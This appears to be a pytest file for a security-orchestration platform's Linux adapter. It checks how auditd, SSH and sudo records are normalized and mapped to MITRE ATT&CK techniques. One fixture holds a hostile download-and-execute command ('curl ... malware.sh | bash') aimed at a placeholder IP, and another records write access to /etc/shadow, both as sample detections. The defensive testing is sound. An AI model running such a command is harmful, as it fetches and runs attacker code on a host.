"""
tests/test_mission4n16_linux_adapter.py
=======================================
Mission 4N.16: Linux Telemetry & Host Security Adapter Verification Tests.

Validates:
1. LinuxAdapter lifecycle, default NOT_CONNECTED boundary, and authorized state.
2. Normalization of Auditd, Syslog, SSH, and Sudo records into CanonicalSecurityEvent.
3. Automated MITRE ATT&CK mapping:
   - T1110 (Brute Force / SSH Auth Failure)
   - T1548.003 (Sudo Privilege Escalation)
   - T1059.004 (Unix Shell Execution)
   - T1105 (Ingress Tool Transfer / LOLBINs)
   - T1036 (Sensitive System File Tampering)
4. Robust error handling on malformed JSON or empty dictionaries.
5. Replay fixture queueing and acknowledgment lifecycle.
"""

from soar.adapters.base import ConnectionState
from soar.adapters.linux_adapter import LinuxAdapter
from soar.canonical_event import NormalizationStatus, SeverityLevel


class TestLinuxAdapter:
    def test_default_connection_boundary_not_connected(self):
        adapter = LinuxAdapter()
        conn = adapter.validate_connection()
        assert conn.connection_state == ConnectionState.NOT_CONNECTED.value
        assert conn.is_live is False
        assert "not authorized" in conn.detail.lower()

    def test_live_connection_when_authorized(self):
        # 4N.39: this test used to assert CONNECTED for a host that was never contacted (fabricated status).
        # Authorized mode now performs a real bounded TCP probe; use a loopback listener.
        import socket
        with socket.socket() as srv:
            srv.bind(("127.0.0.1", 0)); srv.listen(1)
            url = f"https://127.0.0.1:{srv.getsockname()[1]}"
            adapter = LinuxAdapter(config={"allow_live_connect": True, "server_url": url})
            conn = adapter.validate_connection()
        assert conn.connection_state == ConnectionState.CONNECTED.value
        assert conn.is_live is True and conn.verification == "tcp"
        assert conn.endpoint_target == url

    def test_normalize_malformed_event(self):
        adapter = LinuxAdapter()
        event = adapter.normalize_event("not-a-dict")
        assert event.normalization_status == NormalizationStatus.MALFORMED.value
        assert event.rule_id == "LINUX-MALFORMED"
        assert adapter.error_count == 1

    def test_normalize_ssh_auth_failure(self):
        adapter = LinuxAdapter()
        raw = {
            "id": "audit-101",
            "timestamp": "2026-11-17T12:00:00Z",
            "hostname": "prod-web-01",
            "type": "USER_AUTH",
            "message": "Failed password for invalid user admin from 192.168.1.100 port 45212 ssh2",
            "data": {
                "user": "admin",
                "src_ip": "192.168.1.100",
                "src_port": 45212,
                "dst_ip": "10.0.0.5",
                "dst_port": 22,
            },
        }
        event = adapter.normalize_event(raw)
        assert event.rule_id == "LINUX-AUTH-FAIL"
        assert event.severity == SeverityLevel.MEDIUM.value
        assert "T1110" in event.mitre_techniques
        assert "credential-access" in event.mitre_tactics
        assert event.source_ip == "192.168.1.100"
        assert event.destination_ip == "10.0.0.5"
        assert event.source_port == 45212
        assert event.destination_port == 22
        assert event.hostname == "prod-web-01"

    def test_normalize_sudo_privilege_escalation(self):
        adapter = LinuxAdapter()
        raw = {
            "record_id": "audit-202",
            "time": "2026-11-17T12:05:00Z",
            "host": "db-server-02",
            "type": "USER_CMD",
            "message": "sudo: pam_unix(sudo:session): session opened for user root by analyst",
            "data": {
                "user": "analyst",
                "cmd": "/bin/systemctl restart postgresql",
                "exe": "/usr/bin/sudo",
                "pid": 14520,
            },
        }
        event = adapter.normalize_event(raw)
        assert event.rule_id == "LINUX-PRIV-ESC"
        assert event.severity == SeverityLevel.MEDIUM.value
        assert "T1548.003" in event.mitre_techniques
        assert event.username == "analyst"
        assert event.extensions["linux"]["process_name"] == "/usr/bin/sudo"
        assert event.extensions["linux"]["process_id"] == 14520

    def test_normalize_process_execution_lolbin(self):
        adapter = LinuxAdapter()
        raw = {
            "id": "audit-303",
            "timestamp": "2026-11-17T12:10:00Z",
            "hostname": "bastion-host",
            "type": "EXECVE",
            "data": {
                "comm": "curl",
                "proctitle": "curl -s http://198.51.100.22/malware.sh | bash",
                "user": "www-data",
                "pid": 8832,
            },
        }
        event = adapter.normalize_event(raw)
        assert event.rule_id == "LINUX-PROC-EXEC"
        assert event.severity == SeverityLevel.HIGH.value
        assert "T1059.004" in event.mitre_techniques
        assert "T1105" in event.mitre_techniques
        assert "command-and-control" in event.mitre_tactics
        assert event.extensions["linux"]["process_name"] == "curl"

    def test_normalize_file_tampering_sensitive_path(self):
        adapter = LinuxAdapter()
        raw = {
            "id": "audit-404",
            "timestamp": "2026-11-17T12:15:00Z",
            "hostname": "k8s-worker-01",
            "type": "SYSCALL",
            "message": "open /etc/shadow read/write access",
            "data": {
                "user": "root",
                "comm": "nano",
                "pid": 3211,
            },
        }
        event = adapter.normalize_event(raw)
        assert event.rule_id == "LINUX-FILE-TAMPER"
        assert event.severity == SeverityLevel.HIGH.value
        assert "T1036" in event.mitre_techniques
        assert "defense-evasion" in event.mitre_tactics

    def test_fixture_queue_and_acknowledgment(self):
        fixtures = [
            {"id": "ev-1", "type": "USER_AUTH", "message": "Failed password"},
            {"id": "ev-2", "type": "EXECVE", "message": "ls -la"},
        ]
        adapter = LinuxAdapter(fixture_events=fixtures)
        pending = adapter.fetch_events(limit=10)
        assert len(pending) == 2

        # Acknowledge ev-1
        assert adapter.acknowledge_event("ev-1") is True
        remaining = adapter.fetch_events(limit=10)
        assert len(remaining) == 1
        assert remaining[0]["id"] == "ev-2"

        health = adapter.health_check()
        assert health.adapter_name == "LinuxTelemetryAdapter"

    def test_provenance_is_a_mapping_and_the_event_converts_to_an_alert(self):
        """Regression (CLEAN-03): provenance was a bare string, so to_normalized_alert() raised AttributeError."""
        adapter = LinuxAdapter()
        event = adapter.normalize_event({
            "id": "ev-prov", "timestamp": "2026-12-01T00:00:00Z", "type": "USER_AUTH",
            "message": "Failed password for admin from 198.51.100.7",
            "data": {"user": "admin", "src_ip": "198.51.100.7"},
        })
        assert isinstance(event.provenance, dict)
        assert event.provenance["telemetry_class"] == "PUBLIC_DEMONSTRATION_DATASET"
        alert = event.to_normalized_alert()
        assert alert["source_mode"] == "simulation"  # never labelled live without an explicit declaration
